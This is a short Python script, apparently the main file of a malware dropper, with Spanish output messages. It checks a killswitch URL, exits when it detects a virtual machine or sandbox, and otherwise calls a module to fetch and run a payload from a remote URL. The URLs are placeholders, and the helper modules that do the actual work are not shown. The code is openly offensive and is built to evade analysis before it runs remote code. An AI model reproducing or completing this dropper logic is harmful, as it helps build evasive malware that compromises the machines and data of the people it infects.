import sys

import killswitch
import vm_detector
import payload

KILLSWITCH_URL = "URL_KILLSWITCH_PLACEHOLDER"
PAYLOAD_URL = "URL_PAYLOAD_PLACEHOLDER"

def main():
    print("[*] Iniciando Dropper...")

    if killswitch.is_killswitch_active(KILLSWITCH_URL):
        print("Killswitch activo. Finalizando ejecución")
        sys.exit(0)

    if vm_detector.is_vm():
        print("Entorno VM/Sandbox detectado. Finalizando ejecución")
        sys.exit(0)

    print("[*] Entorno seguro")
    payload.ejecutar_payload(PAYLOAD_URL)

if __name__ == "__main__":
    main()